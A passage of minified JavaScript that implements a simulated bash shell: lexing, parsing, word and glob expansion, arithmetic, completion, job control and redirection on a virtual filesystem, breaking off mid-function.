Vo={};Oo(Vo,{BUILTINS:()=>st,Incomplete:()=>fe,Interrupt:()=>Le,PACKAGED:()=>co,PKG_OF:()=>Yo,Shell:()=>It,SyntaxErr:()=>Me,Usage:()=>Q,arith:()=>Ko,complete:()=>Pt,globRe:()=>_t,globStr:()=>Ve,lex:()=>jt,opts:()=>X,parse:()=>tt,posix:()=>Bt});function jt(e){let t=[],o=0,n=e.length,s=[],r=(l,d)=>{let c=1,h="",p=null;for(;o<n;){let u=e[o];if(p){if(u==="\\"&&p==='"'){h+=u+(e[o+1]??""),o+=2;continue}u===p&&(p=null)}else if(u==='"'||u==="'")p=u;else if(u===l)c++;else if(u===d&&--c===0)return o++,h;h+=u,o++}throw new fe},a=(l,d)=>{if(e.startsWith("$((",o)){o+=3;let h=r("(",")");e[o]===")"&&o++,d.push({ar:h,q:l});return}if(e[o+1]==="("){o+=2,d.push({cs:r("(",")"),q:l});return}if(e[o+1]==="{"){o+=2,d.push({v:r("{","}"),q:l,br:!0});return}let c=/^\$([A-Za-z_]\w*|[0-9@*#?$!-])/.exec(e.slice(o,o+80));c?(d.push({v:c[1],q:l}),o+=c[0].length):(d.push({c:"$",q:1}),o++)};for(;o<n;){let l=e[o];if(l===" "||l==="	"){o++;continue}if(l==="\\"&&e[o+1]===`
`){o+=2;continue}if(l==="#"){for(;o<n&&e[o]!==`
`;)o++;continue}let d=ws.find(p=>e.startsWith(p,o));if(d){if(o+=d.length,d===`
`&&s.length)for(let u of s.splice(0)){let m="",f=!1;for(;o<n;){let w=e.indexOf(`
`,o);w<0&&(w=n);let g=e.slice(o,w);if(o=Math.min(n,w+1),g===u.tag){f=!0;break}m+=g+`
`}if(!f)throw new fe;u.tok.body=m}let p={t:"op",v:d};if(t.push(p),d==="<<"){for(;e[o]===" ";)o++;let u=/^(['"]?)([A-Za-z_]\w*)\1/.exec(e.slice(o));if(!u)throw new Me("syntax error near unexpected token `newline'");o+=u[0].length,p.quoted=!!u[1],s.push({tag:u[2],tok:p})}continue}let c=[],h=o;for(;o<n;){let p=e[o];if(/[\s;|&()<>]/.test(p))break;if(p==="\\"){if(o+1>=n)throw new fe;c.push({c:e[o+1],q:1}),o+=2;continue}if(p==="'"){let u=e.indexOf("'",o+1);if(u<0)throw new fe;c.push({e:1});for(let m of e.slice(o+1,u))c.push({c:m,q:1});o=u+1;continue}if(p==='"'){for(o++,c.push({e:1});;){if(o>=n)throw new fe;let u=e[o];if(u==='"'){o++;break}if(u==="\\"&&'"\\$`\n'.includes(e[o+1])){e[o+1]!==`
`&&c.push({c:e[o+1],q:1}),o+=2;continue}if(u==="$"){a(1,c);continue}if(u==="`"){o++;let m=e.indexOf("`",o);if(m<0)throw new fe;c.push({cs:e.slice(o,m),q:1}),o=m+1;continue}c.push({c:u,q:1}),o++}continue}if(p==="$"){a(0,c);continue}if(p==="`"){o++;let u=e.indexOf("`",o);if(u<0)throw new fe;c.push({cs:e.slice(o,u),q:0}),o=u+1;continue}c.push({c:p,q:0}),o++}t.push({t:"word",items:c,raw:e.slice(h,o)})}if(s.length)throw new fe;return t}function tt(e){let t=jt(e),o=0,n=()=>t[o],s=w=>n()?.t==="op"&&n().v===w,r=()=>n()?.t==="word"?n().raw:null,a=w=>new Me(`syntax error near unexpected token \`${!w||w.v===`
`?"newline":w.v??w.raw}'`),l=w=>{if(!n())throw new fe;if(r()!==w)throw a(n());o++},d=()=>{for(;s(`
`)||s(";");)o++},c=()=>{for(;s(`
`);)o++};function h(w){let g=[];for(d();o<t.length&&!(r()&&w?.has(r()));){if(s(")")){if(w?.has(")"))break;throw a(n())}if(s(";;")){if(w?.has(";;"))break;throw a(n())}let y=p(),b=";";if(n()?.t==="op"&&["&&","||",";","&",`
`].includes(n().v)){if(b=n().v,o++,(b==="&&"||b==="||")&&(c(),o>=t.length))throw new fe}else if(n()&&!(r()&&w?.has(r()))&&!(w&&s(")"))&&!s(";;"))throw a(n());g.push({node:y,op:b===`
`?";":b}),d()}if(w&&o>=t.length)throw new fe;return{k:"list",items:g}}function p(){let w=!1;r()==="!"&&(w=!0,o++);let g=[m()];for(;s("|");){if(o++,c(),o>=t.length)throw new fe;g.push(m())}return g.length===1&&!w?g[0]:{k:"pipe",cmds:g,neg:w}}function u(w){for(;n()?.t==="op"&&ys.has(n().v);){let g=t[o++];if(g.v==="2>&1"||g.v==="1>&2"||g.v===">&2"){w.push({op:g.v==="2>&1"?"2>&1":"1>&2"});continue}if(g.v==="<<"){w.push({op:"<<",body:g.body,quoted:g.quoted});continue}if(n()?.t!=="word")throw a(n());w.push({op:g.v,w:t[o++]})}}function m(){let w=r(),g;if(s("(")){o++;let y=h(new Set([")"]));return o++,g={k:"group",body:y,sub:!0,redirs:[]},u(g.redirs),g}if(w==="{"){o++;let y=h(new Set(["}"]));return o++,g={k:"group",body:y,redirs:[]},u(g.redirs),g}if(w==="for"){if(o++,!n())throw new fe;let y=t[o++].raw;if(!Bo(y))throw new Me(`\`${y}': not a valid identifier`);c();let b=null;if(r()==="in")for(o++,b=[];n()?.t==="word";)b.push(t[o++]);d(),l("do");let C=h(new Set(["done"]));return o++,g={k:"for",v:y,words:b,body:C,redirs:[]},u(g.redirs),g}if(w==="while"||w==="until"){o++;let y=h(new Set(["do"]));o++;let b=h(new Set(["done"]));return o++,g={k:"while",until:w==="until",cond:y,body:b,redirs:[]},u(g.redirs),g}if(w==="if"){o++;let y=[],b=null,C=h(new Set(["then"]));for(o++,y.push([C,h(new Set(["elif","else","fi"]))]);r()==="elif";){o++;let H=h(new Set(["then"]));o++,y.push([H,h(new Set(["elif","else","fi"]))])}return r()==="else"&&(o++,b=h(new Set(["fi"]))),l("fi"),g={k:"if",br:y,els:b,redirs:[]},u(g.redirs),g}if(w==="case"){o++;let y=t[o++];if(!y)throw new fe;c(),l("in"),d();let b=[];for(;r()!=="esac";){if(!n())throw new fe;s("(")&&o++;let C=[t[o++]];for(;s("|");)o++,C.push(t[o++]);if(!s(")"))throw a(n());o++;let H=h(new Set([";;","esac"]));s(";;")&&o++,d(),b.push([C,H])}return o++,{k:"case",w:y,arms:b,redirs:[]}}if(w&&bs.has(w))throw a(n());if(n()?.t==="word"&&t[o+1]?.v==="("&&t[o+2]?.v===")"&&Bo(w)){if(o+=3,c(),!n())throw new fe;return{k:"func",name:w,body:m()}}for(g={k:"simple",assigns:[],words:[],redirs:[],line:""},u(g.redirs);n()?.t==="word";){let y=t[o],b=!g.words.length&&/^([A-Za-z_]\w*)(\+?)=/.exec(y.raw);b?(g.assigns.push({name:b[1],add:!!b[2],items:y.items.slice(b[0].length)}),o++):(g.words.push(y),o++),u(g.redirs)}if(!g.words.length&&!g.assigns.length&&!g.redirs.length)throw n()?a(n()):new fe;return g}let f=h(null);if(o<t.length)throw a(n());return f}function Go(e){let t=-1;for(let o=0;o<e.length;o++){if(e[o].c!=="{"||e[o].q)continue;let n=0,s=[],r=-1;for(let c=o;c<e.length;c++){let h=e[c];if(!(h.q||!h.c))if(h.c==="{")n++;else if(h.c==="}"){if(--n===0){r=c;break}}else h.c===","&&n===1&&s.push(c)}if(r<0)continue;let a=e.slice(0,o),l=e.slice(r+1),d=null;if(s.length){let c=[o,...s,r];d=c.slice(0,-1).map((h,p)=>e.slice(h+1,c[p+1]))}else{let c=e.slice(o+1,r).map(p=>p.c??"\0").join(""),h=/^(-?\d+)\.\.(-?\d+)(?:\.\.(\d+))?$/.exec(c);if(h){let p=+h[1],u=+h[2],m=+(h[3]||1)||1,f=/^-?0\d/.test(h[1])||/^-?0\d/.test(h[2])?Math.max(h[1].length,h[2].length):0;d=[];for(let w=p;(p<=u?w<=u:w>=u)&&(d.push([...String(w).padStart(f,"0")].map(g=>({c:g,q:0}))),!(d.length>5e3));w+=p<=u?m:-m);}else if(h=/^([A-Za-z])\.\.([A-Za-z])$/.exec(c)){let p=h[1].charCodeAt(0),u=h[2].charCodeAt(0);d=[];for(let m=p;p<=u?m<=u:m>=u;m+=p<=u?1:-1)d.push([{c:String.fromCharCode(m),q:0}])}}if(!d){t=o;continue}return d.flatMap(c=>Go([...a,...c,...l]))}return[e]}function _t(e,t=!0){let o="";for(let n=0;n<e.length;n++){let{c:s,q:r}=e[n];if(r)o+=s.replace(/[.*+?^${}()|[\]\\]/g,"\\$&");else if(s==="*")o+=".*";else if(s==="?")o+=".";else if(s==="["){let a=n+1;for(;a<e.length&&(e[a].c!=="]"||a===n+1);)a++;if(a>=e.length)o+="\\[";else{let l=e.slice(n+1,a).map(d=>d.c).join("");/^[!^]/.test(l)&&(l="^"+l.slice(1)),o+="["+Bt(l).replace(/\\/g,"\\\\")+"]",n=a}}else o+=s.replace(/[.*+?^${}()|[\]\\]/g,"\\$&")}return new RegExp(t?`^${o}$`:o,"s")}function Ko(e,t,o){let n=e.match(/\d+|[A-Za-z_]\w*|\+\+|--|\*\*|<=|>=|==|!=|&&|\|\||[+\-*/%]=|[-+*/%()<>=!?:]|\$\w+/g)||[],s=0,r=p=>{p=p.replace(/^\$/,"");let u=t(p);return u===""||u==null?0:Math.trunc(Number(u))||0},a=[["||"],["&&"],["==","!="],["<",">","<=",">="],["+","-"],["*","/","%"],["**"]],l={"||":(p,u)=>+(p||u?1:0),"&&":(p,u)=>p&&u?1:0,"==":(p,u)=>+(p===u),"!=":(p,u)=>+(p!==u),"<":(p,u)=>+(p<u),">":(p,u)=>+(p>u),"<=":(p,u)=>+(p<=u),">=":(p,u)=>+(p>=u),"+":(p,u)=>p+u,"-":(p,u)=>p-u,"*":(p,u)=>p*u,"/":(p,u)=>{if(!u)throw new Me("division by 0");return Math.trunc(p/u)},"%":(p,u)=>{if(!u)throw new Me("division by 0");return p%u},"**":(p,u)=>p**u},d=()=>{let p=n[s++];if(p===void 0)throw new Me("syntax error: operand expected");if(p==="("){let u=h();return s++,u}if(p==="-")return-d();if(p==="+")return d();if(p==="!")return+!d();if(p==="++"||p==="--"){let u=n[s++],m=r(u)+(p==="++"?1:-1);return o(u,m),m}if(/^\d/.test(p))return/^0\d/.test(p)?parseInt(p,8):+p;if(n[s]==="++"||n[s]==="--"){let u=r(p);return o(p,u+(n[s]==="++"?1:-1)),s++,u}if(n[s]==="="){s++;let u=h();return o(p,u),u}if(/^[+\-*/%]=$/.test(n[s]||"")){let u=n[s++][0],m=l[u](r(p),h());return o(p,m),m}return r(p)},c=p=>{if(p===a.length)return d();let u=c(p+1);for(;a[p].includes(n[s]);){let m=n[s++];u=l[m](u,c(p+1))}return u},h=()=>{let p=c(0);if(n[s]==="?"){s++;let u=h();s++;let m=h();return p?u:m}return p};return n.length?h():0}function X(e,t,o={},{code:n=1,stopAtFirst:s=!1}={}){let r={},a=[],l=e.args,d=new Set([...t.matchAll(/(\w):/g)].map(p=>p[1])),c=new Set(t.replace(/:/g,"")),h=`
Try '${e.name} --help' for more information.`;for(let p=0;p<l.length;p++){let u=l[p];if(u==="--"){a.push(...l.slice(p+1));break}if(u.startsWith("--")){let[m,...f]=u.slice(2).split("="),w=Object.keys(o).find(y=>y.replace(":","")===m);if(!w)throw new Q(`${e.name}: unrecognized option '${u}'${h}`,n);let g=o[w];if(w.endsWith(":")){let y=f.length?f.join("="):l[++p];if(y===void 0)throw new Q(`${e.name}: option '--${m}' requires an argument${h}`,n);r[g]=y}else r[g]=f.length?f.join("="):!0;continue}if(u.length>1&&u[0]==="-"){for(let m=1;m<u.length;m++){let f=u[m];if(!c.has(f))throw new Q(`${e.name}: invalid option -- '${f}'${h}`,n);if(d.has(f)){let w=u.slice(m+1)||l[++p];if(w===void 0)throw new Q(`${e.name}: option requires an argument -- '${f}'${h}`,n);r[f]=w;break}r[f]=!0}continue}if(s){a.push(...l.slice(p));break}a.push(u)}return[r,a]}function vs(e,t){let o=null,n=3;for(let s of t){if(s.length<2||s==="env_")continue;let r=ks(e,s);r<n&&r<Math.max(2,e.length-0)&&(n=r,o=s)}return e.length>1&&n<=(e.length<=3?1:2)?o:null}function ks(e,t){let o=Array.from({length:e.length+1},(n,s)=>[s,...Array(t.length).fill(0)]);for(let n=1;n<=t.length;n++)o[0][n]=n;for(let n=1;n<=e.length;n++)for(let s=1;s<=t.length;s++)o[n][s]=Math.min(o[n-1][s]+1,o[n][s-1]+1,o[n-1][s-1]+(e[n-1]!==t[s-1])),n>1&&s>1&&e[n-1]===t[s-2]&&e[n-2]===t[s-1]&&(o[n][s]=Math.min(o[n][s],o[n-2][s-2]+1));return o[e.length][t.length]}function ho(e){return e.k==="simple"?[...e.assigns.map(t=>t.name+"="+t.items.map(o=>o.c??"").join("")),...e.words.map(t=>t.raw),...e.redirs.map(t=>t.op+(t.w?" "+t.w.raw:""))].join(" "):e.k==="pipe"?e.cmds.map(ho).join(" | "):e.k==="list"?e.items.map(t=>ho(t.node)).join("; "):e.k==="for"?`for ${e.v} in …; do …; done`:e.k}function Pt(e,t){let o=/(?:^|[\s|;&(<>])((?:\\.|[^\s|;&(<>])*)$/.exec(t),n=o?o[1]:"",s=t.slice(0,t.length-n.length),r=/(^|[|;&(]|\bsudo)\s*$/.test(s);if(n.startsWith("$")){let m=n.slice(1);return{word:n,items:[...new Set([...Object.keys(e.vars),"RANDOM","UID"])].filter(f=>f.startsWith(m)).sort().map(f=>({v:"$"+f,label:"$"+f}))}}if(r&&!n.includes("/")&&!n.startsWith("~")){let m=new Set([...Object.keys(e.aliases),...Object.keys(e.funcs),...[...st].filter(f=>/^[a-z]+$/.test(f))]);for(let f of e.vars.PATH.split(":"))try{for(let[w]of e.vfs.list(f,e.who))m.add(w)}catch{}return{word:n,items:[...m].filter(f=>f.startsWith(n)&&!e.missing.has(f)).sort().map(f=>({v:f+" ",label:f}))}}let a=n.replace(/\\(.)/g,"$1"),l=a.lastIndexOf("/")+1,d=a.slice(0,l),c=a.slice(l),h=[],p=d.startsWith("~/")?e.vars.HOME+d.slice(1):d||".";try{h=e.vfs.list(e.abs(p),e.who)}catch{return{word:n,items:[]}}let u=/\b(cd|rmdir|pushd)\s+$/.test(s);return{word:n,items:h.filter(([m,f])=>m.startsWith(c)&&(c.startsWith(".")||!m.startsWith("."))&&(!u||(f.t==="l"?e.vfs.tryGet(e.abs(p+"/"+m))?.t:f.t)==="d")).map(([m,f])=>{let w=(f.t==="l"?e.vfs.tryGet(e.abs(p+"/"+m))?.t:f.t)==="d";return{v:d+m.replace(/([ '"()&;$*?[\]])/g,"\\$1")+(w?"/":" "),label:m+(w?"/":"")}})}}var fe,Me,Le,mt,ft,ws,Bo,ys,bs,Ve,Bt,It,Q,st,co,Yo,gt=Nt(()=>{Ne();fe=class extends Error{},Me=class extends Error{},Le=class extends Error{},mt=class{constructor(t){this.code=t}},ft=class{constructor(t){this.kind=t}},ws=["&&","||","&>>","&>","2>&1","1>&2",">&2","2>>","2>","1>>","1>","<<<","<<",">>",">|",";;","|","&",";","(",")","<",">",`
`],Bo=e=>/^[A-Za-z_]\w*$/.test(e);ys=new Set(["<",">",">>",">|","2>","2>>","1>","1>>","&>","&>>","2>&1","1>&2",">&2","<<<","<<"]),bs=new Set(["then","do","done","fi","else","elif","}","esac"]);Ve=e=>_t([...e].map(t=>({c:t,q:0}))),Bt=e=>e.replace(/\[:(\w+):\]/g,(t,o)=>({digit:"0-9",alpha:"A-Za-z",alnum:"A-Za-z0-9",upper:"A-Z",lower:"a-z",space:"\\s",punct:"!-\\/:-@\\[-`{-~",xdigit:"0-9A-Fa-f",blank:" \\t"})[o]??"");It=class{constructor({vfs:t,users:o,user:n,host:s,procs:r,cmds:a,now:l,net:d={},note:c=()=>{},missing:h=[]}){Object.assign(this,{vfs:t,users:o,host:s,procs:r,cmds:a,now:l,net:d,note:c}),this.missing=new Set(h),this.frames=[],this.funcs={},this.aliases={},this.history=[],this.jobs=[],this.code=0,this.pos=[],this.jobSeq=0,this.dirs=[],this.vars={},this.exported=new Set,this.login(n),this.term=null,this.job=null,this.lastBg=""}get who(){return this.user}login(t){let o=this.users[t];this.user={name:t,...o},Object.assign(this.vars,{USER:t,LOGNAME:t,HOME:o.home,SHELL:"/bin/bash",PWD:o.home,OLDPWD:this.vars.OLDPWD,LANG:"en_US.UTF-8",TERM:"xterm-256color",PATH:t==="root"?"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin":"/usr/local/bin:/usr/bin:/bin",EDITOR:"nano",HOSTNAME:this.host}),["USER","LOGNAME","HOME","SHELL","PWD","LANG","TERM","PATH","EDITOR"].forEach(n=>this.exported.add(n)),this.cwd=o.home}pushFrame(t,o){this.frames.push({kind:t,user:this.user,cwd:this.cwd,vars:{...this.vars},host:this.host,vfs:this.vfs,procs:this.procs,exported:new Set(this.exported)}),o()}popFrame(){let t=this.frames.pop();return t?(Object.assign(this,{user:t.user,cwd:t.cwd,vars:t.vars,host:t.host,vfs:t.vfs,procs:t.procs,exported:t.exported}),t):null}prompt(){let t=this.user.home,o=this.cwd===t?"~":this.cwd.startsWith(t+"/")?"~"+this.cwd.slice(t.length):this.cwd;return{user:this.user.name,host:this.host,dir:o,sym:this.user.name==="root"?"#":"$"}}abs(t){return ce(t,this.cwd)}get(t){if(/^\d+$/.test(t))return t==="0"?this.scriptName??"bash":this.pos[t-1]??"";switch(t){case"?":return String(this.code);case"#":return String(this.pos.length);case"$":return"2114";case"!":return String(this.lastBg);case"@":case"*":return this.pos.join(" ");case"-":return"himBHs";case"RANDOM":return String(Math.floor(Math.random()*32768));case"SECONDS":return String(Math.floor((this.now()-(this.born??=this.now()))/1e3));case"PWD":return this.cwd;case"UID":case"EUID":return String(this.user.uid)}return this.vars[t]??""}set(t,o){this.vars[t]=String(o),t==="PATH"&&this.note("path-changed",this.vars.PATH)}async param(t){let o;if(o=/^#([\w@*]+)$/.exec(t))return o[1]==="@"||o[1]==="*"?String(this.pos.length):String([...this.get(o[1])].length);if(o=/^([\w@*#?]+)$/.exec(t))return this.get(o[1]);if(o=/^(\w+)(:?[-=+?])([\s\S]*)$/.exec(t)){let n=this.get(o[1]),s=o[2][0]===":"?n==="":this.vars[o[1]]===void 0&&!/^\d/.test(o[1]),r=async()=>await this.expandStr(o[3]),a=o[2].at(-1);if(a==="-")return s?r():n;if(a==="="){if(s){let l=await r();return this.set(o[1],l),l}return n}if(a==="+")return s?"":r();if(s)throw new Me(`${o[1]}: ${o[3]||"parameter null or not set"}`);return n}if(o=/^(\w+)(##?|%%?)([\s\S]+)$/.exec(t)){let n=this.get(o[1]),s=await this.expandStr(o[3]),r=o[2].length===2,a=Ve(s),l=[...Array(n.length+1).keys()];if(o[2][0]==="#"){let c=(r?l.reverse():l).find(h=>a.test(n.slice(0,h)));return c==null?n:n.slice(c)}let d=(r?l:l.reverse()).find(c=>a.test(n.slice(c)));return d==null?n:n.slice(0,d)}if(o=/^(\w+)(\/\/?)([^/]+)(?:\/([\s\S]*))?$/.exec(t)){let n=_t([...await this.expandStr(o[3])].map(s=>({c:s,q:0})),!1);return this.get(o[1]).replace(new RegExp(n.source,o[2]==="//"?"g":""),(await this.expandStr(o[4]??"")).replace(/\$/g,"$$$$"))}if(o=/^(\w+):(-?\d+|\s-\d+)(?::(-?\d+))?$/.exec(t)){let n=this.get(o[1]),s=+o[2];return s<0&&(s=Math.max(0,n.length+s)),o[3]==null?n.slice(s):+o[3]<0?n.slice(s,+o[3]):n.slice(s,s+ +o[3])}if(o=/^(\w+)(\^\^?|,,?)$/.exec(t)){let n=this.get(o[1]),s=r=>o[2][0]==="^"?r.toUpperCase():r.toLowerCase();return o[2].length===2?s(n):s(n.slice(0,1))+n.slice(1)}throw new Me(`\${${t}}: bad substitution`)}async capture(t){let o="",n={cwd:this.cwd,vars:{...this.vars}};return await this.exec(tt(t),{in:null,out:s=>o+=s,err:this.errTop??(()=>{}),tty:!1,sub:!0}),this.cwd=n.cwd,this.vars=n.vars,o.replace(/\n+$/,"")}async expandStr(t){return(await this.expandItems(jt('"'+t.replace(/"/g,'\\"')+'"')[0]?.items??[],{split:!1})).join(" ")}async expandItems(t,{split:o=!0,pattern:n=!1}={}){let s=o?Go(t):[t],r=[];for(let l of s){if(l[0]?.c==="~"&&!l[0].q){let u=1;for(;u<l.length&&l[u].c&&l[u].c!=="/"&&!l[u].q;)u++;let m=l.slice(1,u).map(w=>w.c).join(""),f=m?this.users[m]?.home:this.vars.HOME;f&&(l=[...[...f].map(w=>({c:w,q:1})),...l.slice(u)])}let d=[],c=[],h=!1,p=()=>{(h||c.length)&&d.push(c),c=[],h=!1};for(let u of l){if(u.e){h=!0;continue}if(u.c!==void 0){c.push(u);continue}if(u.v==="@"&&u.q&&o){this.pos.forEach((y,b)=>{b&&p(),h=!0;for(let C of y)c.push({c:C,q:1})});continue}let m;if(u.v!==void 0?m=u.br?await this.param(u.v):this.get(u.v):u.cs!==void 0?m=await this.capture(u.cs):m=String(Ko(await this.expandStr(u.ar),y=>this.get(y),(y,b)=>this.set(y,b))),u.q||!o){u.q&&(h=!0);for(let y of m)c.push({c:y,q:u.q?1:0});continue}let f=/^\s/.test(m),w=/\s$/.test(m),g=m.split(/\s+/).filter(Boolean);f&&c.length&&p(),g.forEach((y,b)=>{b&&p();for(let C of y)c.push({c:C,q:0})}),w&&g.length&&p()}p(),r.push(...d)}if(n)return r[0]??[];if(!o)return[r.map(l=>l.map(d=>d.c).join("")).join(" ")];let a=[];for(let l of r){if(l.some(d=>!d.q&&"*?[".includes(d.c))){let d=this.glob(l);if(d.length){a.push(...d);continue}}a.push(l.map(d=>d.c).join(""))}return a}glob(t){let o=[[]];for(let r of t)r.c==="/"?o.push([]):o.at(-1).push(r);let s=[o.length>1&&!o[0].length?"/":""];return o.forEach((r,a)=>{if(!r.length){a&&a===o.length-1&&(s=s.map(h=>h+"/"));return}let l=r.some(h=>!h.q&&"*?[".includes(h.c)),d=a===o.length-1,c=[];for(let h of s){let p=h===""?"":h.endsWith("/")?h:h+"/";if(!l){let f=p+r.map(w=>w.c).join("");this.vfs.tryGet(this.abs(f),{who:this.who,follow:!1})&&c.push(f);continue}let u=_t(r),m=[];try{m=this.vfs.list(this.abs(h||"."),this.who)}catch{}for(let[f,w]of m)u.test(f)&&(r[0].c==="."||!f.startsWith("."))&&(d||w.t!=="f")&&c.push(p+f)}s=c}),s}async run(t){let o=tt(t);if(!o.items.length)return this.code;let n=this.newJob(t.trim()),s={in:null,out:r=>this.term.write(r),err:r=>this.term.write(r),tty:!0,job:n};return this.errTop=s.err,n.start(async()=>{try{return await this.exec(o,s)}catch(r){return this.trap(r,s)}}),this.foreground(n)}trap(t,o){if(t instanceof Le)return 130;if(t instanceof mt)return o.tty&&!o.sub&&this.term?.exitShell?.(t.code),t.code;if(t instanceof ft)return 0;if(t instanceof Me)return o.err(`bash: ${t.message}
`),1;if(t instanceof fe)return o.err(`bash: syntax error: unexpected end of file
`),2;throw t}newJob(t){let o=this,n={cmd:t,state:"running",waiters:new Set,aborted:!1,id:0};return n.start=s=>{n.done=s().then(r=>(n.state="done",n.code=r,n.proc&&o.procs.drop(n.proc.pid),{type:"done",code:r}))},n.stopP=()=>new Promise(s=>{n.onStop=()=>s({type:"stopped"})}),n.interrupt=()=>{n.aborted=!0,n.state="running";for(let s of[...n.waiters])s.reject(new Le);n.resume?.()},n.stop=()=>n.state!=="running"||!n.waiters.size?!1:(n.state="stopped",n.proc&&(n.proc.stat="T"),n.gate=new Promise(s=>{n.resume=s}),n.onStop?.(),!0),n.cont=()=>{n.state==="stopped"&&(n.state="running",n.proc&&(n.proc.stat="S"),n.resume?.(),n.gate=null)},n.wait=async s=>{if(n.aborted)throw new Le;for(await new Promise((r,a)=>{let l={reject:c=>{clearTimeout(d),n.waiters.delete(l),a(c)}},d=setTimeout(()=>{n.waiters.delete(l),r()},s);n.waiters.add(l)});n.state==="stopped";)if(await n.gate,n.aborted)throw new Le},n}async foreground(t){this.job=t;let o=await Promise.race([t.done,t.stopP()]);return this.job=null,o.type==="stopped"?(t.id||this.track(t),this.term.write(`
[${t.id}]+  Stopped                 ${t.cmd}
`),this.note("job-stopped"),this.code=148,148):(this.jobs=this.jobs.filter(n=>n!==t),this.code=o.code,o.code)}track(t){t.id=Math.max(0,...this.jobs.map(o=>o.id))+1,this.jobs.push(t)}reap(){let t="";for(let o of this.jobs.filter(n=>n.state==="done"))t+=`[${o.id}]+  ${o.killed?"Terminated":o.code?`Exit ${o.code}`:"Done"}`.padEnd(28)+`${o.cmd}
`;return this.jobs=this.jobs.filter(o=>o.state!=="done"),t}async exec(t,o){if(o.job?.aborted)throw new Le;switch(t.k){case"list":{let n=null,s=this.code;for(let{node:r,op:a}of t.items){if(n==="&&"?s!==0:n==="||"&&s===0){a!=="&&"&&a!=="||"?n=null:n=a;continue}if(a==="&"?(this.background(r,o),s=0):s=await this.exec(r,o),this.code=s,n=a==="&&"||a==="||"?a:null,s!==0&&!n&&this.flags?.e&&o.sub&&!o.cond&&!r.neg)throw new mt(s)}return s}case"pipe":{let n=o.in,s=0;this.note("pipeline",t.cmds.length);let r=this.frames.length,a=t.cmds.length>1?{vars:{...this.vars},cwd:this.cwd}:null;for(let l=0;l<t.cmds.length;l++){let d=l===t.cmds.length-1,c="";s=await this.exec(t.cmds[l],d?{...o,in:n}:{...o,in:n,out:h=>{if(c+=h,c.length>4e6)throw new Le},tty:!1,piped:!0}),n=c,a&&(this.vars={...a.vars},this.frames.length===r&&(this.cwd=a.cwd))}return t.neg?+!s:s}case"group":return this.withRedirs(t,o,async n=>{if(!t.sub)return this.exec(t.body,n);let s={cwd:this.cwd,vars:{...this.vars}};try{return await this.exec(t.body,{...n,sub:!0})}catch(r){if(r instanceof mt)return r.code;throw r}finally{this.cwd=s.cwd,this.vars=s.vars}});case"func":return this.funcs[t.name]=t.body,0;case"if":return this.withRedirs(t,o,async n=>{for(let[s,r]of t.br)if(await this.exec(s,{...n,cond:!0})===0)return this.exec(r,n);return t.els?this.exec(t.els,n):0});case"for":return this.withRedirs(t,o,async n=>{let s=t.words?(await Promise.all(t.words.map(a=>this.expandItems(a.items)))).flat():[...this.pos],r=0;this.note("loop");for(let a of s){this.set(t.v,a);try{r=await this.exec(t.body,n)}catch(l){if(l instanceof ft){if(l.kind==="break")break;continue}throw l}}return r});case"while":return this.withRedirs(t,o,async n=>{let s=0,r=0,a=n.in!=null?{...n,feed:{s:n.in}}:n,l={...a,cond:!0};for(this.note("loop");await this.exec(t.cond,l)===0!==t.until;){if(++r%200===0&&await o.job?.wait(0),r>2e5)throw new Le;try{s=await this.exec(t.body,a)}catch(d){if(d instanceof ft){if(d.kind==="break")break;continue}throw d}}return s});case"case":{let n=(await this.expandItems(t.w.items,{split:!1}))[0];for(let[s,r]of t.arms)for(let a of s)if(_t(await this.expandItems(a.items,{split:!1,pattern:!0})).test(n))return this.exec(r,o);return 0}case"simple":return this.simple(t,o)}}background(t,o){let n=this.newJob(ho(t)),s={...o,in:"",job:n,tty:!1,bg:!0};this.track(n);let r=t.words?.[0]?.raw??"bash";n.proc=this.procs?.spawn({cmd:n.cmd,name:r,user:this.user.name,tty:"pts/0",stat:"S",onKill:()=>{n.killed=!0,n.interrupt()}}),this.lastBg=n.proc?.pid??0,o.err(`[${n.id}] ${this.lastBg}
`),this.note("job-bg"),n.start(async()=>{try{return await this.exec(t,s)}catch(a){return this.trap(a,s)}})}async withRedirs(t,o,n){if(!t.redirs?.length)return n(o);let s={...o},r={},a=async(l,d)=>{let[c,...h]=await this.expandItems(l.items);if(h.length||c===void 0)throw new Me(`${l.raw}: ambiguous redirect`);let p=this.abs(c);return p==="/dev/null"?()=>{}:p==="/dev/stderr"?o.err:p==="/dev/stdout"||p==="/dev/tty"?o.out:(r[p]||(this.vfs.write(p,"",this.who,{append:d}),r[p]=!0),this.note("redirect",d?">>":">"),this.note("wrote",p),u=>this.vfs.write(p,u,this.who,{append:!0}))};try{for(let l of t.redirs)if(l.op==="<"){let[d]=await this.expandItems(l.w.items);if(!d)return o.err(`bash: ${l.w.raw}: ambiguous redirect
`),1;let c=this.abs(d);s.in=c==="/dev/null"?"":this.vfs.read(c,this.who),this.note("redirect","<"),this.note("read",c)}else if(l.op==="<<<")s.in=(await this.expandItems(l.w.items,{split:!1}))[0]+`
`;else if(l.op==="<<")s.in=l.quoted?l.body:await this.expandStr(l.body.replace(/\\/g,"\\\\")),this.note("redirect","<<");else if(l.op==="2>&1")s.err=s.out,this.note("redirect","2>&1");else if(l.op==="1>&2")s.out=s.err,s.tty=!1;else{let d=await a(l.w,l.op.includes(">>"));l.op.startsWith("2")?(s.err=d,this.note("redirect","2>")):l.op.startsWith("&")?(s.out=s.err=d,s.tty=!1):(s.out=d,s.tty=!1)}}catch(l){if(l instanceof ne)return o.err(`bash: ${l.path?this.pretty(l.path)+": ":""}${l.message}
`),1;throw l}return n(s)}pretty(t){return t.startsWith(this.cwd+"/")?t.slice(this.cwd.length+1):t}async simple(t,o){let n=[],s=t.words;if(s.length&&!o.noalias){let l=new Set;for(;s.length&&this.aliases[s[0].raw]!==void 0&&!l.has(s[0].raw);){let d=s[0].raw;l.add(d);let c=jt(this.aliases[d]);if(c.some(h=>h.t==="op")){let h=s.slice(1).map(p=>p.raw).join(" ");return this.note("alias-used",d),this.exec(tt(this.aliases[d]+" "+h),{...o,noalias:!0})}s=[...c,...s.slice(1)],d!=="ls"&&d!=="grep"&&this.note("alias-used",d)}}for(let l of s)n.push(...await this.expandItems(l.items));let r=[];for(let l of t.assigns)r.push([l,(await this.expandItems(l.items,{split:!1}))[0]]);if(this.flags?.x){let l=d=>d===""||/[\s'"$*?;|&<>()#~]/.test(d)?`'${d.replace(/'/g,"'\\''")}'`:d;o.err(`\x1B[2m+ ${[...r.map(([d,c])=>`${d.name}=${l(c??"")}`),...n.map(l)].join(" ")}\x1B[0m
